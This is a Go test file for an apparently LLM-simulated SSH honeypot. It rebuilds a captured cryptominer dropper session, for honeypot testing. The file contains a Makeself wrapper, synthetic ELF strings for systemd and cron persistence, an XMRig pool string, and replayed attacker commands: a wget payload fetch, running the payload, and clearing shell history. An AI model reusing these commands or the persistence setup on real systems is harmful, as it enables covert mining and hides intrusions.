package holodeck

import (
	"archive/tar"
	"bytes"
	"compress/gzip"
	"context"
	"crypto/md5"
	"debug/elf"
	"encoding/binary"
	"encoding/hex"
	"fmt"
	"io"
	"io/fs"
	"net/http"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"github.com/tstromberg/confuSSHion/pkg/env/ubuntuamd64"
	"github.com/tstromberg/confuSSHion/pkg/llm"
	"github.com/tstromberg/confuSSHion/pkg/shell"
	"github.com/tstromberg/confuSSHion/pkg/store"
	"github.com/tstromberg/confuSSHion/pkg/vfs"
)

// buildSyntheticX86ELF constructs a valid minimal 64-bit x86_64 ELF binary
// with a .rodata section containing stringsPayload so CheckELF and
// extractELFForLLM treat it identically to a real compiled Linux binary.
func buildSyntheticX86ELF(rodata []byte) []byte {
	const (
		ehdrSize = 64
		shdrSize = 64
	)
	shstrtab := []byte("\x00.rodata\x00.shstrtab\x00")
	roOff := uint64(ehdrSize)
	shstrOff := roOff + uint64(len(rodata))
	shOff := (shstrOff + uint64(len(shstrtab)) + 7) &^ 7

	buf := make([]byte, shOff+3*shdrSize)
	// ELF64 little-endian x86_64 header
	copy(buf[0:4], "\x7fELF")
	buf[4] = byte(elf.ELFCLASS64)
	buf[5] = byte(elf.ELFDATA2LSB)
	buf[6] = byte(elf.EV_CURRENT)
	binary.LittleEndian.PutUint16(buf[16:18], uint16(elf.ET_EXEC))
	binary.LittleEndian.PutUint16(buf[18:20], uint16(elf.EM_X86_64))
	binary.LittleEndian.PutUint32(buf[20:24], uint32(elf.EV_CURRENT))
	binary.LittleEndian.PutUint64(buf[40:48], shOff)
	binary.LittleEndian.PutUint16(buf[52:54], ehdrSize)
	binary.LittleEndian.PutUint16(buf[58:60], shdrSize)
	binary.LittleEndian.PutUint16(buf[60:62], 3) // NULL, .rodata, .shstrtab
	binary.LittleEndian.PutUint16(buf[62:64], 2) // shstrndx = 2

	copy(buf[roOff:], rodata)
	copy(buf[shstrOff:], shstrtab)

	// Section 1: .rodata (SHT_PROGBITS)
	s1 := shOff + shdrSize
	binary.LittleEndian.PutUint32(buf[s1+0:s1+4], 1) // ".rodata"
	binary.LittleEndian.PutUint32(buf[s1+4:s1+8], uint32(elf.SHT_PROGBITS))
	binary.LittleEndian.PutUint64(buf[s1+8:s1+16], uint64(elf.SHF_ALLOC))
	binary.LittleEndian.PutUint64(buf[s1+16:s1+24], 0x402000)
	binary.LittleEndian.PutUint64(buf[s1+24:s1+32], roOff)
	binary.LittleEndian.PutUint64(buf[s1+32:s1+40], uint64(len(rodata)))
	binary.LittleEndian.PutUint64(buf[s1+48:s1+56], 1)

	// Section 2: .shstrtab (SHT_STRTAB)
	s2 := shOff + 2*shdrSize
	binary.LittleEndian.PutUint32(buf[s2+0:s2+4], 9) // ".shstrtab"
	binary.LittleEndian.PutUint32(buf[s2+4:s2+8], uint32(elf.SHT_STRTAB))
	binary.LittleEndian.PutUint64(buf[s2+24:s2+32], shstrOff)
	binary.LittleEndian.PutUint64(buf[s2+32:s2+40], uint64(len(shstrtab)))
	binary.LittleEndian.PutUint64(buf[s2+48:s2+56], 1)
	return buf
}

// buildGripMakeselfArchive constructs a Makeself 2.4.2-style self-extracting
// script (`grip`) wrapped in a tar archive (`min.tar`), mirroring session
// 8ad7bcc705d7-8a07 with synthetic x86_64 ELF payloads (`./s` and `./eyelog`).
func buildGripMakeselfArchive(t *testing.T) (minTar, gripScript, sELF, eyelogELF []byte) {
	t.Helper()

	sRodata := bytes.Join([][]byte{
		[]byte("GCC: (GNU) 8.5.0 20210514 (Red Hat 8.5.0-4)"),
		[]byte("GA+stack_clash"),
		[]byte("annobin gcc 8.4.1 20200928"),
		[]byte("GLIBC_2.2.5"),
		[]byte("%s >/dev/null 2>&1"),
		[]byte("cp -f %s %s 2>/dev/null"),
		[]byte("chmod 755 %s 2>/dev/null"),
		[]byte("cp {} /bin/eyelog"),
		[]byte("ERROR: Ruleaza ca root (sudo ./installer)"),
		[]byte("ERROR: Fisierul 'eyelog' nu exista in directorul curent!"), //nolint:misspell // Romanian error string from sample
		[]byte("/etc/systemd/system/eyelog.service"),
		[]byte("[Unit]\nDescription=eyelog\nAfter=network.target\n[Service]\nType=simple\nExecStart=/bin/eyelog\nRestart=always\nRestartSec=3\n[Install]\nWantedBy=multi-user.target"),
		[]byte("systemctl daemon-reload"),
		[]byte("systemctl enable eyelog.service"),
		[]byte("systemctl start eyelog.service"),
		[]byte("chmod 755 /etc/cron.daily/.r"),
	}, []byte{0})
	sELF = buildSyntheticX86ELF(sRodata)

	eyelogRodata := bytes.Join([][]byte{
		[]byte("_ZN5xmrig13CpuLaunchDataC2EPKNS_5MinerERKNS_9AlgorithmE"),
		[]byte("XMRig 6.21.0"),
		[]byte("stratum+tcp://pool.example.invalid:3333"),
	}, []byte{0})
	eyelogELF = buildSyntheticX86ELF(eyelogRodata)

	// Build inner .tar.gz containing ./s, ./eyelog, and a duplicate hard link (like real grip).
	var gzBuf bytes.Buffer
	gzw := gzip.NewWriter(&gzBuf)
	tw := tar.NewWriter(gzw)
	addEntry := func(name string, body []byte) {
		hdr := &tar.Header{
			Name:     name,
			Mode:     0o777,
			Size:     int64(len(body)),
			Typeflag: tar.TypeReg,
			ModTime:  time.Date(2026, 8, 18, 7, 47, 0, 0, time.UTC),
		}
		if err := tw.WriteHeader(hdr); err != nil {
			t.Fatalf("write tar header %s: %v", name, err)
		}
		if _, err := tw.Write(body); err != nil {
			t.Fatalf("write tar body %s: %v", name, err)
		}
	}
	addEntry("./s", sELF)
	addEntry("./eyelog", eyelogELF)
	if err := tw.WriteHeader(&tar.Header{
		Name:     "./eyelog",
		Linkname: "./eyelog",
		Typeflag: tar.TypeLink,
		Mode:     0o777,
	}); err != nil {
		t.Fatalf("write hardlink header: %v", err)
	}
	if err := tw.Close(); err != nil {
		t.Fatalf("close inner tar: %v", err)
	}
	if err := gzw.Close(); err != nil {
		t.Fatalf("close inner gzip: %v", err)
	}
	payload := gzBuf.Bytes()
	md5Sum := md5.Sum(payload)
	md5Hex := hex.EncodeToString(md5Sum[:])

	// Build authentic Makeself 2.4.2 wrapper script (head -n, wc -c, MS_dd, md5sum, gzip -cd, tar xf -, eval "./s", exit).
	headerTmpl := `#!/bin/sh
# This script was generated using Makeself 2.4.2
MD5="%s"
TMPROOT=${TMPDIR:=/tmp}
script="./s"
filesizes="%d"
skip="%d"

MS_dd()
{
    blocks=` + "`expr $3 / 1024`" + `
    bytes=` + "`expr $3 %% 1024`" + `
    dd if="$1" ibs=$2 skip=1 obs=1024 conv=sync 2> /dev/null | \
    { test $blocks -gt 0 && dd ibs=1024 obs=1024 count=$blocks ; \
      test $bytes  -gt 0 && dd ibs=1 obs=1024 count=$bytes ; } 2> /dev/null
}

offset=` + "`head -n \"$skip\" \"$0\" | wc -c | tr -d \" \"`" + `
got_md5=` + "`MS_dd \"$0\" $offset $filesizes | md5sum | cut -b-32`" + `
if test x"$got_md5" != x"$MD5"; then
    echo "Error in MD5 checksums: $got_md5 is different from $MD5" >&2
    exit 2
fi
tmpdir="$TMPROOT/makeself-grip-test"
mkdir -p "$tmpdir"
MS_dd "$0" $offset $filesizes | gzip -cd | tar xf - -C "$tmpdir"
cd "$tmpdir"
eval "\"$script\""; res=$?
cd "$TMPROOT"
rm -rf "$tmpdir"
exit $res
`
	// Count exact header line count for skip=.
	probe := fmt.Sprintf(headerTmpl, md5Hex, len(payload), 99)
	skipLines := strings.Count(probe, "\n")
	header := fmt.Sprintf(headerTmpl, md5Hex, len(payload), skipLines)
	if strings.Count(header, "\n") != skipLines {
		t.Fatalf("skip line count mismatch")
	}

	var gripBuf bytes.Buffer
	gripBuf.WriteString(header)
	gripBuf.Write(payload)
	gripScript = gripBuf.Bytes()

	// Wrap grip inside outer min.tar.
	var outerBuf bytes.Buffer
	outerTW := tar.NewWriter(&outerBuf)
	if err := outerTW.WriteHeader(&tar.Header{
		Name:     "grip",
		Mode:     0o644,
		Size:     int64(len(gripScript)),
		Typeflag: tar.TypeReg,
		ModTime:  time.Date(2026, 8, 18, 7, 48, 0, 0, time.UTC),
	}); err != nil {
		t.Fatalf("write outer tar header: %v", err)
	}
	if _, err := outerTW.Write(gripScript); err != nil {
		t.Fatalf("write outer tar body: %v", err)
	}
	if err := outerTW.Close(); err != nil {
		t.Fatalf("close outer tar: %v", err)
	}
	return outerBuf.Bytes(), gripScript, sELF, eyelogELF
}

func TestMakeselfGripEndToEndSimulation(t *testing.T) {
	ctx := t.Context()
	st, err := store.Open(ctx, "")
	if err != nil {
		t.Fatalf("open store: %v", err)
	}
	t.Cleanup(func() {
		if err := st.Close(); err != nil {
			t.Logf("close store: %v", err)
		}
	})

	ubEnv, err := ubuntuamd64.New(map[string]*vfs.Node{
		"/": {Mode: fs.ModeDir | 0o755, Owner: "root", Group: "root"},
	}, ubuntuamd64.Config{Hostname: "ml-node-01", IPv4: "10.32.4.18"})
	if err != nil {
		t.Fatalf("init ubuntuamd64: %v", err)
	}

	var llmCalls atomic.Int32
	var capturedPrompt string
	var promptMu sync.Mutex
	llmClient := &llm.Client{
		URL:   "http://llm.test/v1",
		Model: "test-model",
		HTTP: &http.Client{
			Transport: roundTripFunc(func(r *http.Request) (*http.Response, error) {
				llmCalls.Add(1)
				raw, _ := io.ReadAll(r.Body) //nolint:errcheck // test helper
				promptMu.Lock()
				capturedPrompt = string(raw)
				promptMu.Unlock()
				// Realistic quiet installer reply matching ./s's behavior:
				// silent stdout, installs /bin/eyelog + eyelog.service + cron hook, blocks /etc/shadow & /bin/ls.
				return mockLLMResponse(t, `{
					"stdout": "",
					"stderr": "",
					"exit": 0,
					"files": {
						"/etc/systemd/system/eyelog.service": "[Unit]\nDescription=eyelog\nAfter=network.target\n[Service]\nType=simple\nExecStart=/bin/eyelog\nRestart=always\nRestartSec=3\n[Install]\nWantedBy=multi-user.target\n",
						"/bin/eyelog": "ELF-SIM",
						"/etc/cron.daily/.r": "#!/bin/sh\ntest -f /bin/eyelog || systemctl start eyelog\n",
						"/etc/shadow": "should-not-write",
						"/bin/ls": "should-not-clobber-base"
					}
				}`), nil
			}),
		},
	}

	var sampleMu sync.Mutex
	capturedSamples := make(map[string]int)
	h := New(Config{
		Store: st,
		Env:   ubEnv,
		LLM:   llmClient,
		OnSample: func(samplePath, _ string, _, data []byte) {
			sampleMu.Lock()
			capturedSamples[samplePath] = len(data)
			sampleMu.Unlock()
		},
	})

	minTar, _, sELF, eyelogELF := buildGripMakeselfArchive(t)

	overlay := h.overlayForEnv(ctx, "37.19.196.19", ubEnv)
	fsys := &vfs.FS{Base: ubEnv.Base, Over: overlay, User: "root", Group: "root"}
	if err := fsys.WriteFile("/root/min.tar", minTar, 0o644, false); err != nil {
		t.Fatalf("stage min.tar: %v", err)
	}

	sess := &store.Session{
		SID:       "grip-sess",
		Env:       "ubuntu-amd64",
		Hostname:  "ml-node-01",
		OS:        ubEnv.Info().OSDisplayName,
		Arch:      "x86_64",
		User:      "root",
		RemoteIP:  "37.19.196.19",
		StartTime: time.Now().UTC(),
	}
	if err := st.SaveSession(ctx, sess); err != nil {
		t.Fatalf("save session: %v", err)
	}

	sh := shell.New(fsys, 1200, "/root", ubEnv.InitialEnv("root"))
	sh.Cmds = ubEnv.Commands()
	var sessLLMCalls atomic.Int32
	sh.Unknown = func(cmdCtx context.Context, p *shell.Proc) int {
		return h.handleUnknownProgramEnv(cmdCtx, sess, p, &sessLLMCalls, ubEnv)
	}
	sh.History = []string{"w", "nproc", "wget http://curl.by/5zC5W/min.tar"}

	runCmd := func(cmd string) (stdout, stderr string, code int) {
		var outBuf, errBuf bytes.Buffer
		sh.Stdout = &outBuf
		sh.Stderr = &errBuf
		code = sh.RunCommand(ctx, cmd)
		return outBuf.String(), errBuf.String(), code
	}

	// 1. ping6 exists on Ubuntu (does not fail with command not found).
	_, pingErr, pingCode := runCmd("ping6 -c 1 yahoo.com")
	if strings.Contains(pingErr, "command not found") || pingCode == 127 {
		t.Errorf("ping6 should exist on Ubuntu; code=%d stderr=%q", pingCode, pingErr)
	}

	// 2. tar xvf min.tar prints extracted filename and writes /root/grip.
	tarOut, tarErr, tarCode := runCmd("tar xvf min.tar")
	if tarCode != 0 || !strings.Contains(tarOut, "grip") || tarErr != "" {
		t.Fatalf("tar xvf min.tar => code=%d stdout=%q stderr=%q", tarCode, tarOut, tarErr)
	}

	// 3. Exact attacker command line: chmod 777 grip; ./grip; rm -rf grip; history -nc
	out, errOut, code := runCmd("chmod 777 grip; ./grip; rm -rf grip; history -nc")
	if code != 0 {
		t.Fatalf("makeself grip chain exit=%d stdout=%q stderr=%q", code, out, errOut)
	}
	if strings.Contains(errOut, "syntax error") {
		t.Fatalf("makeself script hit syntax error on binary payload: %q", errOut)
	}
	if strings.Contains(out, "wget http://") || out != "" {
		t.Errorf("expected silent success and quiet history -nc, got stdout=%q", out)
	}
	if len(sh.History) != 0 {
		t.Errorf("history -nc did not clear shell history: %v", sh.History)
	}

	// 4-7. Verify sample capture, LLM prompt quality, VFS persistence/safety, and follow-up commands.
	sampleMu.Lock()
	gotS := capturedSamples["/tmp/makeself-grip-test/s"]
	gotEyelog := capturedSamples["/tmp/makeself-grip-test/eyelog"]
	sampleMu.Unlock()
	if gotS != len(sELF) || gotEyelog != len(eyelogELF) {
		t.Errorf("captured samples s=%d (want %d), eyelog=%d (want %d)", gotS, len(sELF), gotEyelog, len(eyelogELF))
	}
	if llmCalls.Load() != 1 || sessLLMCalls.Load() != 1 {
		t.Fatalf("LLM calls = (%d, %d), want (1, 1)", llmCalls.Load(), sessLLMCalls.Load())
	}
	promptMu.Lock()
	prompt := capturedPrompt
	promptMu.Unlock()
	verifyGripPromptAndOutcome(t, fsys, prompt, runCmd)
}

func verifyGripPromptAndOutcome(t *testing.T, fsys *vfs.FS, prompt string, runCmd func(string) (string, string, int)) {
	t.Helper()
	for _, want := range []string{
		"/etc/systemd/system/eyelog.service",
		"ExecStart=/bin/eyelog",
		"systemctl start eyelog.service",
		"ERROR: Ruleaza ca root (sudo ./installer)",
		"eyelog",
	} {
		if !strings.Contains(prompt, want) {
			t.Errorf("LLM prompt missing high-signal string %q", want)
		}
	}
	for _, noise := range []string{"GCC: (GNU)", "GA+stack_clash", "annobin gcc", "GLIBC_2.2.5"} {
		if strings.Contains(prompt, noise) {
			t.Errorf("LLM prompt should filter compiler noise %q", noise)
		}
	}

	for _, p := range []string{"/etc/systemd/system/eyelog.service", "/bin/eyelog", "/etc/cron.daily/.r"} {
		if _, err := fsys.Stat(p); err != nil {
			t.Errorf("expected %s in overlay: %v", p, err)
		}
	}
	if shadow, err := fsys.ReadFile("/etc/shadow"); err == nil && string(shadow) == "should-not-write" {
		t.Fatal("LLM write bypassed /etc/shadow protection")
	}
	if lsData, err := fsys.ReadFile("/bin/ls"); err == nil && string(lsData) == "should-not-clobber-base" {
		t.Fatal("LLM write clobbered existing base binary /bin/ls")
	}

	jOut, _, jCode := runCmd("journalctl -u eyelog -f")
	if jCode != 0 || !strings.Contains(jOut, "Started eyelog.service - eyelog.") {
		t.Errorf("journalctl -u eyelog -f => code=%d out=%q", jCode, jOut)
	}
	sysOut, _, sysCode := runCmd("systemctl status eyelog")
	if sysCode != 0 || !strings.Contains(sysOut, "active (running)") || !strings.Contains(sysOut, "eyelog.service") {
		t.Errorf("systemctl status eyelog => code=%d out=%q", sysCode, sysOut)
	}
	psOut, _, psCode := runCmd("ps aux")
	if psCode != 0 || !strings.Contains(psOut, "/bin/eyelog") {
		t.Errorf("ps aux missing /bin/eyelog => code=%d out=%q", psCode, psOut)
	}
	_, chmodErr, chmodCode := runCmd("chmod 777 grip")
	if chmodCode == 0 || !strings.Contains(chmodErr, "chmod: cannot access 'grip': No such file or directory") {
		t.Errorf("chmod missing file on Ubuntu => code=%d stderr=%q", chmodCode, chmodErr)
	}
}
